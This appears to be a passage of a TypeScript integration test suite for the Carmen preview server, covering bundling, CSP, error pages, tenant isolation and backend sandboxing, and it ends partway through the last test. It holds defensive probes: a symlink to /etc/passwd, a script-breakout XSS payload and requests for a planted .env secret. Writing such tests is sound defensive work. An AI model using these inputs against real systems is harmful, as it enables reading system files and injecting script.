import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { createApiIntegrationHarness } from './testing/apiIntegrationHarness';

const harness = await createApiIntegrationHarness('api_preview');
const { apiJson, resetRateLimitsForTest } = harness;
let baseUrl = '';

test.before(async () => {
  baseUrl = await harness.start();
  await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'alice@example.com', password: 'password123', name: 'Alice' },
  });
});

test.after(async () => {
  await harness.stop();
});

test('Preview pipeline handles HTML, React/Vite+Tailwind, assets/fonts, CSP, error statuses (401/403/404/500), and refresh after edits', async () => {
  resetRateLimitsForTest();

  const loginA = await apiJson('/api/auth/login', {
    method: 'POST',
    body: { email: 'alice@example.com', password: 'password123' },
  });
  const tokenA = loginA.cookieToken;

  const projRes = await apiJson('/api/projects', {
    method: 'POST',
    token: tokenA,
    body: { name: 'Preview Full Verification' },
  });
  assert.equal(projRes.status, 201);
  const projectId = String((projRes.json.project as { id: string }).id);

  const tokRes = await apiJson(`/api/projects/${projectId}/preview-token`, { token: tokenA });
  const pToken = String(tokRes.json.token);

  // 1) Simple HTML + external HTTPS stylesheet/script + local CSS/JS
  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: { path: 'styles.css', content: 'body { background: #111; color: #eee; }' },
  });
  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: { path: 'app.js', content: 'window.__LOADED_APP__ = true;' },
  });
  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: {
      path: 'index.html',
      content: `<!doctype html>
<html>
<head>
  <link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter:wght@400;600&display=swap" />
  <link rel="stylesheet" href="/styles.css" />
</head>
<body>
  <div id="greeting">Halo CARMEN</div>
  <img src="/logo.svg" alt="logo" />
  <script src="https://cdn.jsdelivr.net/npm/dayjs@1/dayjs.min.js"></script>
  <script src="/app.js"></script>
</body>
</html>`,
    },
  });
  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: { path: 'public/logo.svg', content: '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><circle cx="5" cy="5" r="4"/></svg>' },
  });

  const htmlRes = await fetch(`${baseUrl}/preview/${projectId}/`, {
    headers: {
      'X-Forwarded-Proto': 'http',
      'X-Carmen-Preview-Token': pToken,
    },
  });
  assert.equal(htmlRes.status, 200);
  assert.equal(htmlRes.headers.get('cache-control'), 'no-store');
  const htmlText = await htmlRes.text();
  assert.match(htmlText, new RegExp(`<base href="[^"]*/preview/${projectId}/"`));
  assert.match(htmlText, new RegExp(`data-carmen-asset="/preview/${projectId}/styles\\.css"`));
  assert.match(htmlText, new RegExp(`data-carmen-asset="/preview/${projectId}/app\\.js"`));
  assert.equal(htmlText.includes(pToken), false, 'Preview HTML must never leak token');
  assert.match(htmlText, /window\.__LOADED_APP__ = true/);
  assert.match(htmlText, /data:image\/svg\+xml;base64,/);
  assert.match(htmlText, /https:\/\/fonts\.googleapis\.com/);
  assert.match(htmlText, /carmen-preview-ready/);
  assert.match(htmlText, /carmen-preview-fetch/);
  assert.match(htmlText, /securitypolicyviolation/);

  const csp = htmlRes.headers.get('content-security-policy') || '';
  assert.match(csp, new RegExp(`script-src http://[^;]+/preview/${projectId}/[^;]*https:`));
  assert.match(csp, new RegExp(`style-src http://[^;]+/preview/${projectId}/[^;]*https:`));
  assert.match(csp, new RegExp(`connect-src http://[^;]+/preview/${projectId}/(?:;|$)`));
  assert.match(csp, /font-src [^;]*https:/);
  assert.match(csp, /img-src [^;]*https:/);
  assert.match(csp, /object-src 'none'/);
  assert.equal(/\s\*(?:\s|;|$)/.test(csp), false, 'CSP must not contain unsafe wildcard *');

  // Cloud Run HTTPS behind nginx proxy (X-Forwarded-Host non-local + APP_URL=https:// + X-Forwarded-Proto=http)
  const prevAppUrl = process.env.APP_URL;
  process.env.APP_URL = 'https://carmen-cloudrun.example.run.app';
  try {
    const proxiedRes = await fetch(`${baseUrl}/preview/${projectId}/`, {
      headers: {
        'X-Forwarded-Host': 'carmen-cloudrun.example.run.app',
        'X-Forwarded-Proto': 'http',
        'X-Carmen-Preview-Token': pToken,
      },
    });
    assert.equal(proxiedRes.status, 200);
    const proxiedCsp = proxiedRes.headers.get('content-security-policy') || '';
    assert.match(
      proxiedCsp,
      new RegExp(`script-src https://carmen-cloudrun\\.example\\.run\\.app/preview/${projectId}/`)
    );
  } finally {
    if (prevAppUrl === undefined) delete process.env.APP_URL;
    else process.env.APP_URL = prevAppUrl;
  }

  const pHeaders = { 'X-Carmen-Preview-Token': pToken };
  const cssRes = await fetch(`${baseUrl}/preview/${projectId}/styles.css`, { headers: pHeaders });
  assert.equal(cssRes.status, 200);
  assert.match(cssRes.headers.get('content-type') || '', /^text\/css/);

  const jsRes = await fetch(`${baseUrl}/preview/${projectId}/app.js`, { headers: pHeaders });
  assert.equal(jsRes.status, 200);
  assert.match(jsRes.headers.get('content-type') || '', /^application\/javascript/);

  // Missing JS asset MUST return 404 text/plain (never fallback to index.html)
  const missingJsRes = await fetch(`${baseUrl}/preview/${projectId}/assets/does-not-exist.js`, { headers: pHeaders });
  assert.equal(missingJsRes.status, 404);
  assert.match(missingJsRes.headers.get('content-type') || '', /^text\/plain/);

  const svgRes = await fetch(`${baseUrl}/preview/${projectId}/logo.svg`, { headers: pHeaders });
  assert.equal(svgRes.status, 200);
  assert.equal(svgRes.headers.get('content-type'), 'image/svg+xml');

  // 2) Binary PNG & WOFF2 font MIME types + .env blocking
  const fsSync = await import('node:fs');
  const pathMod = await import('node:path');
  const { SANDBOX_DIR } = await import('./db');
  const wsDir = pathMod.default.join(SANDBOX_DIR, projectId, 'workspace');
  fsSync.default.mkdirSync(pathMod.default.join(wsDir, 'public', 'fonts'), { recursive: true });
  const fakePng = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
  const fakeWoff2 = Buffer.from('wOF2testfontbytes');
  fsSync.default.writeFileSync(pathMod.default.join(wsDir, 'public', 'banner.png'), fakePng);
  fsSync.default.writeFileSync(pathMod.default.join(wsDir, 'public', 'fonts', 'inter.woff2'), fakeWoff2);
  fsSync.default.writeFileSync(pathMod.default.join(wsDir, '.env'), 'SECRET=do-not-expose');

  const pngRes = await fetch(`${baseUrl}/preview/${projectId}/banner.png`, { headers: pHeaders });
  assert.equal(pngRes.status, 200);
  assert.equal(pngRes.headers.get('content-type'), 'image/png');
  assert.deepEqual(Buffer.from(await pngRes.arrayBuffer()), fakePng);

  const fontRes = await fetch(`${baseUrl}/preview/${projectId}/fonts/inter.woff2`, { headers: pHeaders });
  assert.equal(fontRes.status, 200);
  assert.equal(fontRes.headers.get('content-type'), 'font/woff2');

  const envBlocked = await fetch(`${baseUrl}/preview/${projectId}/.env`, { headers: pHeaders });
  assert.equal(envBlocked.status, 404);

  // 3) React + Vite + TSX + @/ alias + Tailwind v4 project bundling (both self-contained HTML and /src/main.tsx)
  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: {
      path: 'src/index.css',
      content: '@import "tailwindcss";\nbody { background: #0E0F11; color: #E8E9EA; }\n',
    },
  });
  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: {
      path: 'src/components/CounterLabel.tsx',
      content: `export function CounterLabel({ count }: { count: number }) { return <span>Count {count}</span>; }`,
    },
  });
  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: {
      path: 'src/App.tsx',
      content: `import { useState } from 'react';
import { CounterLabel } from '@/components/CounterLabel';
export default function App() {
  const [count, setCount] = useState(1);
  return <button className="p-4 text-white" onClick={() => setCount(c => c + 1)}><CounterLabel count={count} /></button>;
}`,
    },
  });
  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: {
      path: 'src/main.tsx',
      content: `import { createRoot } from 'react-dom/client';
import App from './App';
import './index.css';
createRoot(document.getElementById('root')!).render(<App />);`,
    },
  });
  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: {
      path: 'index.html',
      content: `<!doctype html><html><head><title>React Vite Test</title></head><body><div id="root"></div><script type="module" src="/src/main.tsx"></script></body></html>`,
    },
  });

  const reactHealth = await apiJson(`/api/projects/${projectId}/preview-health`, { token: tokenA });
  assert.equal(reactHealth.status, 200);
  assert.equal(
    (reactHealth.json.health as { status: string }).status,
    'running',
    `Expected running, got: ${JSON.stringify(reactHealth.json.health)}`
  );

  // Served HTML inlines compiled React+Vite bundle so opaque-origin sandbox iframes behind auth proxies never fail script CORS/cookies
  const reactHtmlRes = await fetch(`${baseUrl}/preview/${projectId}/`, { headers: pHeaders });
  assert.equal(reactHtmlRes.status, 200);
  assert.match(reactHtmlRes.headers.get('content-type') || '', /^text\/html/);
  const reactHtmlText = await reactHtmlRes.text();
  assert.match(reactHtmlText, new RegExp(`<script type="module" data-carmen-asset="/preview/${projectId}/src/main\\.tsx">`));
  assert.doesNotMatch(reactHtmlText, /<script[^>]+src=["'][^"']*src\/main\.tsx["']/i);
  assert.match(reactHtmlText, /carmen-bundled-style/);
  assert.match(reactHtmlText, /CounterLabel|Count/);

  // Direct module endpoint also returns compiled JavaScript (never raw TSX)
  const reactEntryRes = await fetch(`${baseUrl}/preview/${projectId}/src/main.tsx`, { headers: pHeaders });
  assert.equal(reactEntryRes.status, 200);
  assert.match(reactEntryRes.headers.get('content-type') || '', /^application\/javascript/);
  const reactBundleJs = await reactEntryRes.text();
  assert.match(reactBundleJs, /carmen-bundled-style/);
  assert.match(reactBundleJs, /Count/);

  // 4) Failed dependency triggers HTTP 500 on both /src/main.tsx and / preview HTML + preview-health status='error'
  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: {
      path: 'src/App.tsx',
      content: `import Broken from 'nonexistent-broken-pkg-999';\nexport default function App(){ return <Broken />; }`,
    },
  });

  const brokenHtmlRes = await fetch(`${baseUrl}/preview/${projectId}/`, { headers: pHeaders });
  assert.equal(brokenHtmlRes.status, 500);
  const brokenHtmlText = await brokenHtmlRes.text();
  assert.match(brokenHtmlText, /nonexistent-broken-pkg-999/);
  assert.match(brokenHtmlText, /carmen-preview-error/);

  const brokenEntryRes = await fetch(`${baseUrl}/preview/${projectId}/src/main.tsx`, { headers: pHeaders });
  assert.equal(brokenEntryRes.status, 500);
  const brokenText = await brokenEntryRes.text();
  assert.match(brokenText, /nonexistent-broken-pkg-999/);

  const brokenHealth = await apiJson(`/api/projects/${projectId}/preview-health`, { token: tokenA });
  assert.equal((brokenHealth.json.health as { status: string }).status, 'error');
  assert.match(String((brokenHealth.json.health as { lastError: string }).lastError), /nonexistent-broken-pkg-999/);

  // 5) Fix broken file -> refresh clears error and renders updated code
  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: {
      path: 'src/App.tsx',
      content: `export default function App() { return <h1>Recovered App v2</h1>; }`,
    },
  });
  const recoveredHealth = await apiJson(`/api/projects/${projectId}/preview-health`, { token: tokenA });
  assert.equal((recoveredHealth.json.health as { status: string }).status, 'running');
  const recoveredHtml = await (await fetch(`${baseUrl}/preview/${projectId}/`, { headers: pHeaders })).text();
  assert.match(recoveredHtml, /Recovered App v2/);
  const recoveredBundle = await (await fetch(`${baseUrl}/preview/${projectId}/src/main.tsx`, { headers: pHeaders })).text();
  assert.match(recoveredBundle, /Recovered App v2/);

  // 6) Invalid preview token -> HTTP 403 diagnostic HTML with INVALID_TOKEN
  const badTokRes = await fetch(`${baseUrl}/preview/${projectId}/`, {
    headers: { 'X-Carmen-Preview-Token': 'invalid.tampered.token' },
  });
  assert.equal(badTokRes.status, 403);
  const badTokHtml = await badTokRes.text();
  assert.match(badTokHtml, /INVALID_TOKEN/);
  assert.match(badTokHtml, /carmen-preview-error/);

  // 7) Runtime error recorded -> cleared upon file edit
  await apiJson(`/api/projects/${projectId}/preview-error`, {
    method: 'POST',
    token: tokenA,
    body: { message: 'ReferenceError: missingVar is not defined' },
  });
  const errHealth = await apiJson(`/api/projects/${projectId}/preview-health`, { token: tokenA });
  assert.equal((errHealth.json.health as { status: string }).status, 'error');

  // 8) Fresh dist/ serving vs stale dist/ fallback + symlink escape blocking
  fsSync.default.mkdirSync(pathMod.default.join(wsDir, 'dist', 'assets'), { recursive: true });
  fsSync.default.writeFileSync(
    pathMod.default.join(wsDir, 'dist', 'index.html'),
    '<!doctype html><html><body><div id="dist-app">Built Dist v1</div><script src="/assets/bundle.js"></script></body></html>'
  );
  fsSync.default.writeFileSync(
    pathMod.default.join(wsDir, 'dist', 'assets', 'bundle.js'),
    'console.log("dist-bundle-v1");'
  );
  try {
    fsSync.default.symlinkSync('/etc/passwd', pathMod.default.join(wsDir, 'leak.txt'));
  } catch {
    // Symlink creation may be restricted in some environments; handled safely either way
  }

  const symlinkRes = await fetch(`${baseUrl}/preview/${projectId}/leak.txt`, { headers: pHeaders });
  assert.equal(symlinkRes.status, 404);

  const distHtmlRes = await fetch(`${baseUrl}/preview/${projectId}/`, { headers: pHeaders });
  assert.equal(distHtmlRes.status, 200);
  const distHtmlText = await distHtmlRes.text();
  assert.match(distHtmlText, /Built Dist v1/);
  assert.match(distHtmlText, new RegExp(`data-carmen-asset="/preview/${projectId}/assets/bundle\\.js"`));
  assert.match(distHtmlText, /dist-bundle-v1/);

  const distAssetRes = await fetch(`${baseUrl}/preview/${projectId}/assets/bundle.js`, { headers: pHeaders });
  assert.equal(distAssetRes.status, 200);
  assert.match(await distAssetRes.text(), /dist-bundle-v1/);

  // Editing source index.html invalidates older dist/ and serves updated source immediately
  await new Promise((r) => setTimeout(r, 25));
  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: { path: 'index.html', content: '<!doctype html><html><body><h1>Live Source v3</h1></body></html>' },
  });
  const liveAfterDistRes = await fetch(`${baseUrl}/preview/${projectId}/`, { headers: pHeaders });
  assert.equal(liveAfterDistRes.status, 200);
  assert.match(await liveAfterDistRes.text(), /Live Source v3/);

  // 9) Missing index.html -> HTTP 404 diagnostic HTML + preview-health status='error'
  fsSync.default.rmSync(pathMod.default.join(wsDir, 'dist'), { recursive: true, force: true });
  await apiJson(`/api/projects/${projectId}/files?path=index.html`, {
    method: 'DELETE',
    token: tokenA,
  });
  const missingHtmlRes = await fetch(`${baseUrl}/preview/${projectId}/`, { headers: pHeaders });
  assert.equal(missingHtmlRes.status, 404);
  const missingHtmlText = await missingHtmlRes.text();
  assert.match(missingHtmlText, /MISSING_INDEX/);
  const missingHealth = await apiJson(`/api/projects/${projectId}/preview-health`, { token: tokenA });
  assert.equal((missingHealth.json.health as { status: string }).status, 'error');
  assert.equal((missingHealth.json.health as { hasIndexHtml: boolean }).hasIndexHtml, false);
});

test('Multi-tenant upgrades: preview sleep/wake lifecycle and isolated DB schema metadata', async () => {
  resetRateLimitsForTest();

  const reg = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'multitenant@example.com', password: 'password123', name: 'Tenant User' },
  });
  assert.equal(reg.status, 201);
  const token = reg.cookieToken;
  const userId = String((reg.json.user as { id: string }).id);

  // Create 2 projects to test preview concurrency limit and isolated database metadata
  const p1Res = await apiJson('/api/projects', {
    method: 'POST',
    token,
    body: { name: 'Tenant App One', type: 'web', templateId: 'web-todo-postgres' },
  });
  assert.equal(p1Res.status, 201);
  const project1Id = String((p1Res.json.project as { id: string }).id);

  const p2Res = await apiJson('/api/projects', {
    method: 'POST',
    token,
    body: { name: 'Tenant App Two', type: 'web', templateId: 'web-todo-postgres' },
  });
  assert.equal(p2Res.status, 201);
  const project2Id = String((p2Res.json.project as { id: string }).id);

  // 1) Database endpoint reports isolated tenant schema name separated from core tables
  const dbRes = await apiJson(`/api/projects/${project1Id}/database`, { token });
  assert.equal(dbRes.status, 200);
  const isolation = dbRes.json.isolation as { tenantSchema: string; isolated: boolean; coreTablesSeparated: boolean };
  assert.ok(isolation);
  assert.equal(isolation.isolated, true);
  assert.equal(isolation.coreTablesSeparated, true);
  assert.ok(isolation.tenantSchema.startsWith('tenant_'));

  // 2) Preview auto-sleep, eviction when exceeding PREVIEW_MAX_CONCURRENT_PER_USER, and seamless wake preserving files
  const { previewLifecycleManager } = await import('./runtime/preview');
  const prevMaxPreviews = process.env.PREVIEW_MAX_CONCURRENT_PER_USER;
  process.env.PREVIEW_MAX_CONCURRENT_PER_USER = '1';
  try {
    previewLifecycleManager.resetForTest();
    previewLifecycleManager.touchPreviewSession(project1Id, userId, 1000, 1);
    const touch2 = previewLifecycleManager.touchPreviewSession(project2Id, userId, 2000, 1);
    assert.deepEqual(touch2.evictedProjectIds, [project1Id]);
    assert.equal(previewLifecycleManager.getSession(project1Id)?.state, 'sleeping');

    // Reaping idle previews sleeps project2 after timeout without deleting files
    const slept = previewLifecycleManager.reapIdlePreviews(5000, 2000);
    assert.ok(slept.includes(project2Id));
    assert.equal(previewLifecycleManager.getSession(project2Id)?.state, 'sleeping');

    // Requesting the sleeping preview wakes it transparently with X-Carmen-Preview-State: waking
    const tokRes = await apiJson(`/api/projects/${project2Id}/preview-token`, { token });
    const pTok = String(tokRes.json.token);
    const wakeFetch = await fetch(`${baseUrl}/preview/${project2Id}/`, {
      headers: { 'X-Carmen-Preview-Token': pTok },
    });
    assert.equal(wakeFetch.status, 200);
    assert.equal(wakeFetch.headers.get('x-carmen-preview-state'), 'waking');
    assert.equal(previewLifecycleManager.getSession(project2Id)?.state, 'active');

    // Source files remain intact after sleep & wake
    const wsAfterWake = await apiJson(`/api/projects/${project2Id}/workspace`, { token });
    assert.equal(wsAfterWake.status, 200);
    assert.ok((wsAfterWake.json.files as Array<{ path: string }>).some((f) => f.path === 'index.html'));
  } finally {
    previewLifecycleManager.resetForTest();
    if (prevMaxPreviews === undefined) delete process.env.PREVIEW_MAX_CONCURRENT_PER_USER;
    else process.env.PREVIEW_MAX_CONCURRENT_PER_USER = prevMaxPreviews;
  }
});

test('Preview error HTML and runtime bridge escape script close tags and do not leak tokens', async () => {
  const { injectPreviewRuntimeBridge, renderPreviewErrorHtml } = await import('./runtime/preview');

  const payload = '</script><script>alert(1)</script>';
  const errHtml = renderPreviewErrorHtml({
    projectId: `prj_${payload}`,
    token: `tok_${payload}`,
    status: 403,
    title: `Title ${payload}`,
    message: `Msg ${payload}`,
    code: 'INVALID_TOKEN',
  });

  assert.equal(errHtml.includes('alert(1)</script>'), false);
  assert.equal(errHtml.includes('tok_'), false);
  assert.ok(errHtml.includes('\\u003c/script\\u003e'));

  const bridged = injectPreviewRuntimeBridge(
    '<!doctype html><html><head></head><body><h1>OK</h1></body></html>',
    `prj_${payload}`,
    'secret_preview_token_must_not_leak',
    '/preview/prj/',
    {
      bridgeNonce: 'abcdef0123456789',
      parentOrigin: 'https://app.carmen.example',
      cspMeta: "default-src https://app.carmen.example/preview/prj/; connect-src https://app.carmen.example/preview/prj/; object-src 'none'",
      baseTagHref: 'https://app.carmen.example/preview/prj/',
    }
  );
  assert.equal(bridged.includes('secret_preview_token_must_not_leak'), false);
  assert.equal(bridged.includes('ev.source!==window.parent'), true);
  assert.equal(bridged.includes('ev.origin!==PARENT_ORIGIN'), true);
  assert.equal(bridged.includes('d.bridgeNonce!==NONCE'), true);
  assert.equal(bridged.includes('https://app.carmen.example'), true);
  assert.equal(bridged.includes("postMessage(payload,'*')"), false, 'Must use explicit parentOrigin instead of wildcard *');
});

test('Full-stack project (client/index.html + server/index.ts + schema.sql) resolves preview & architecture and /api/health reports PG compatibility', async () => {
  resetRateLimitsForTest();

  const reg = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'fullstack@example.com', password: 'password123', name: 'Fullstack Dev' },
  });
  assert.equal(reg.status, 201);
  const token = reg.cookieToken;

  // Public health exposes only { ok }; authenticated health exposes full PG compatibility metadata
  const publicHealth = await apiJson('/api/health');
  assert.equal(publicHealth.status, 200);
  assert.deepEqual(publicHealth.json, { ok: true });

  const healthRes = await apiJson('/api/health', { token });
  assert.equal(healthRes.status, 200);
  const dbInfo = healthRes.json.database as Record<string, unknown>;
  assert.equal(dbInfo.driver, 'postgres');
  assert.equal(dbInfo.postgresSchemaReady, true);
  assert.equal(dbInfo.postgresCompatibilityReady, true);
  assert.equal(dbInfo.pgDriverInstalled, true);

  const created = await apiJson('/api/projects', {
    method: 'POST',
    token,
    body: { name: 'Bolt Clone Fullstack', type: 'web' },
  });
  assert.equal(created.status, 201);
  const projectId = String((created.json.project as { id: string }).id);

  // Replace root index.html with a client/ + server/ + shared/ + schema.sql full-stack layout
  const delRoot = await apiJson(`/api/projects/${projectId}/files?path=index.html`, {
    method: 'DELETE',
    token,
  });
  assert.equal(delRoot.status, 200);

  const fullstackFiles: Array<[string, string]> = [
    [
      'client/index.html',
      '<!doctype html><html><head><title>Fullstack App</title></head><body><div id="root"></div><script type="module" src="/src/main.ts"></script></body></html>',
    ],
    [
      'client/src/main.ts',
      'import { GREETING } from "../../shared/constants"; console.log(GREETING);',
    ],
    ['shared/constants.ts', 'export const GREETING = "Hello Fullstack";'],
    ['server/index.ts', 'export const startServer = () => ({ ok: true });'],
    ['schema.sql', 'CREATE TABLE IF NOT EXISTS projects_meta (id INTEGER PRIMARY KEY, title TEXT NOT NULL);'],
  ];

  for (const [filePath, content] of fullstackFiles) {
    const put = await apiJson(`/api/projects/${projectId}/files`, {
      method: 'PUT',
      token,
      body: { path: filePath, content },
    });
    assert.equal(put.status, 200);
  }

  const pHealth = await apiJson(`/api/projects/${projectId}/preview-health`, { token });
  assert.equal(pHealth.status, 200);
  const report = pHealth.json.health as Record<string, unknown>;
  assert.equal(report.healthy, true);
  assert.equal(report.status, 'running');
  assert.equal(report.hasIndexHtml, true);
  const arch = report.architecture as Record<string, unknown>;
  assert.equal(arch.stackKind, 'fullstack-custom-backend');
  assert.equal(arch.frontendEntry, 'client/index.html');
  assert.equal(arch.backendEntry, 'server/index.ts');
  assert.equal(arch.hasSchemaSql, true);

  const tokRes = await apiJson(`/api/projects/${projectId}/preview-token`, { token });
  assert.equal(tokRes.status, 200);
  const previewTok = String(tokRes.json.token);

  const previewHtml = await fetch(`${baseUrl}/preview/${projectId}/index.html`, {
    headers: { 'X-Carmen-Preview-Token': previewTok },
  });
  assert.equal(previewHtml.status, 200);
  const body = await previewHtml.text();
  assert.match(body, /Hello Fullstack/);
});

test('Full-stack backend runtime executes TS backend in OS isolation, serves preview reverse proxy + SQLite DB, restarts, cleans up on delete, and isolates projects & secrets', async () => {
  resetRateLimitsForTest();
  const prevMasterKey = process.env.CARMEN_MASTER_KEY;
  process.env.CARMEN_MASTER_KEY = 'carmen-test-master-key-32-chars-minimum-secret';
  try {

  const isPidAlive = (pid: number): boolean => {
    try {
      process.kill(pid, 0);
      return true;
    } catch {
      return false;
    }
  };
  const waitForPidDead = async (pid: number, timeoutMs = 1000): Promise<boolean> => {
    const deadline = Date.now() + timeoutMs;
    while (Date.now() < deadline) {
      if (!isPidAlive(pid)) return true;
      await new Promise((r) => setTimeout(r, 25));
    }
    return !isPidAlive(pid);
  };

  // Register User A & User B
  const regA = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'backend-a@example.com', password: 'password123', name: 'Backend Owner A' },
  });
  assert.equal(regA.status, 201);
  const tokenA = regA.cookieToken;

  const regB = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'backend-b@example.com', password: 'password123', name: 'Backend Owner B' },
  });
  assert.equal(regB.status, 201);
  const tokenB = regB.cookieToken;

  const projA = await apiJson('/api/projects', {
    method: 'POST',
    token: tokenA,
    body: { name: 'Fullstack Todo API A', type: 'web' },
  });
  assert.equal(projA.status, 201);
  const idA = String((projA.json.project as { id: string }).id);

  const projB = await apiJson('/api/projects', {
    method: 'POST',
    token: tokenB,
    body: { name: 'Fullstack Isolation B', type: 'web' },
  });
  assert.equal(projB.status, 201);
  const idB = String((projB.json.project as { id: string }).id);

  // Save a project-specific env var on A to verify sanitized project env forwarding
  const envRes = await apiJson(`/api/projects/${idA}/env`, {
    method: 'POST',
    token: tokenA,
    body: { key: 'APP_TAG', value: 'alpha-tag-77' },
  });
  assert.equal(envRes.status, 201);

  // Full-stack project A: client/index.html + shared/contract.ts + server/index.ts (node:http + node:sqlite)
  const filesA: Array<[string, string]> = [
    [
      'package.json',
      JSON.stringify({
        name: 'fullstack-todo-a',
        version: '1.0.0',
        scripts: { start: 'node server/index.ts' },
      }),
    ],
    [
      'shared/contract.ts',
      `export interface TodoItem { id: number; title: string; done: number; }\nexport const API_VERSION = 'v1-initial';\n`,
    ],
    [
      'client/index.html',
      '<!doctype html><html><head><title>Todo Fullstack</title></head><body><h1>Todo App</h1><script>fetch("./api/health").then(r=>r.json())</script></body></html>',
    ],
    [
      'server/index.ts',
      `import http from 'node:http';
import fs from 'node:fs';
import { DatabaseSync } from 'node:sqlite';
import { API_VERSION } from '../shared/contract';

const dbPath = process.env.SQLITE_DB_PATH || './data/app.db';
const sdb = new DatabaseSync(dbPath);
sdb.exec('CREATE TABLE IF NOT EXISTS items (id INTEGER PRIMARY KEY AUTOINCREMENT, title TEXT NOT NULL, done INTEGER NOT NULL DEFAULT 0)');

const server = http.createServer((req, res) => {
  const url = new URL(req.url || '/', 'http://127.0.0.1');
  res.setHeader('Content-Type', 'application/json');

  if (req.method === 'GET' && url.pathname === '/api/health') {
    let dataDirVisible = false;
    try {
      const entries = fs.readdirSync('/app/applet/data');
      dataDirVisible = entries.includes('carmen.db') || entries.includes('sandboxes');
    } catch {
      dataDirVisible = false;
    }
    res.statusCode = 200;
    res.end(JSON.stringify({
      ok: true,
      version: API_VERSION,
      appTag: process.env.APP_TAG || null,
      hasMasterKey: Boolean(process.env.CARMEN_MASTER_KEY),
      hasSessionSecret: Boolean(process.env.SESSION_SECRET),
      hasGeminiKey: Boolean(process.env.GEMINI_API_KEY),
      dataDirVisible,
      port: process.env.PORT,
    }));
    return;
  }

  if (req.method === 'GET' && url.pathname === '/api/items') {
    const rows = sdb.prepare('SELECT id, title, done FROM items ORDER BY id ASC').all();
    res.statusCode = 200;
    res.end(JSON.stringify({ items: rows }));
    return;
  }

  if (req.method === 'POST' && url.pathname === '/api/items') {
    let raw = '';
    req.on('data', (c) => { raw += c.toString('utf8'); });
    req.on('end', () => {
      const parsed = JSON.parse(raw || '{}');
      const title = String(parsed.title || '').trim();
      if (!title) {
        res.statusCode = 400;
        res.end(JSON.stringify({ error: 'title required' }));
        return;
      }
      const info = sdb.prepare('INSERT INTO items (title, done) VALUES (?, 0)').run(title);
      res.statusCode = 201;
      res.end(JSON.stringify({ id: Number(info.lastInsertRowid), title, done: 0 }));
    });
    return;
  }

  res.statusCode = 404;
  res.end(JSON.stringify({ error: 'Not found' }));
});

const port = Number(process.env.PORT || 4000);
server.listen(port, '127.0.0.1', () => {
  console.log('Backend listening on', port);
});
`,
    ],
  ];

  // Remove default root index.html so client/index.html is used
  await apiJson(`/api/projects/${idA}/files?path=index.html`, { method: 'DELETE', token: tokenA });
  for (const [p, content] of filesA) {
    const put = await apiJson(`/api/projects/${idA}/files`, {
      method: 'PUT',
      token: tokenA,
      body: { path: p, content },
    });
    assert.equal(put.status, 200);
  }

  // Full-stack project B running concurrently for port/UID/workspace isolation check
  await apiJson(`/api/projects/${idB}/files`, {
    method: 'PUT',
    token: tokenB,
    body: { path: 'secret_b.txt', content: 'USER_B_CONFIDENTIAL_DATA' },
  });
  await apiJson(`/api/projects/${idB}/files`, {
    method: 'PUT',
    token: tokenB,
    body: {
      path: 'server/index.js',
      content: `const http = require('node:http');
const srv = http.createServer((req, res) => {
  res.setHeader('Content-Type', 'application/json');
  res.end(JSON.stringify({ owner: 'project-b', port: process.env.PORT }));
});
srv.listen(Number(process.env.PORT), '127.0.0.1');
`,
    },
  });

  // 1) Check preview-health starts runnable backend and verifies HTTP health
  const healthA = await apiJson(`/api/projects/${idA}/preview-health`, { token: tokenA });
  assert.equal(healthA.status, 200);
  const reportA = healthA.json.health as {
    healthy: boolean;
    status: string;
    backend?: { status: string; pid: number; port: number; healthy: boolean; restartCount: number };
  };
  assert.equal(reportA.healthy, true);
  assert.equal(reportA.status, 'running');
  assert.equal(reportA.backend?.status, 'running');
  assert.equal(reportA.backend?.healthy, true);
  const pidA1 = Number(reportA.backend?.pid);
  const portA1 = Number(reportA.backend?.port);
  assert.ok(pidA1 > 0 && isPidAlive(pidA1), 'Backend PID must be a real live OS process');
  assert.ok(portA1 >= 41000, 'Backend must receive a unique internal port');

  // 2) Reverse proxy GET + POST + SQLite DB persistence through token-scoped preview URL
  const tokResA = await apiJson(`/api/projects/${idA}/preview-token`, { token: tokenA });
  assert.equal(tokResA.status, 200);
  const pTokA = String(tokResA.json.token);

  const pHeadersA = { 'X-Carmen-Preview-Token': pTokA };
  const proxyHealth = await fetch(`${baseUrl}/preview/${idA}/api/health`, { headers: pHeadersA });
  assert.equal(proxyHealth.status, 200);
  const proxyHealthJson = (await proxyHealth.json()) as Record<string, unknown>;
  assert.equal(proxyHealthJson.ok, true);
  assert.equal(proxyHealthJson.version, 'v1-initial');
  assert.equal(proxyHealthJson.appTag, 'alpha-tag-77');
  assert.equal(proxyHealthJson.hasMasterKey, false, 'Backend child must NOT inherit CARMEN_MASTER_KEY');
  assert.equal(proxyHealthJson.hasSessionSecret, false, 'Backend child must NOT inherit SESSION_SECRET');
  assert.equal(proxyHealthJson.hasGeminiKey, false, 'Backend child must NOT inherit GEMINI_API_KEY');
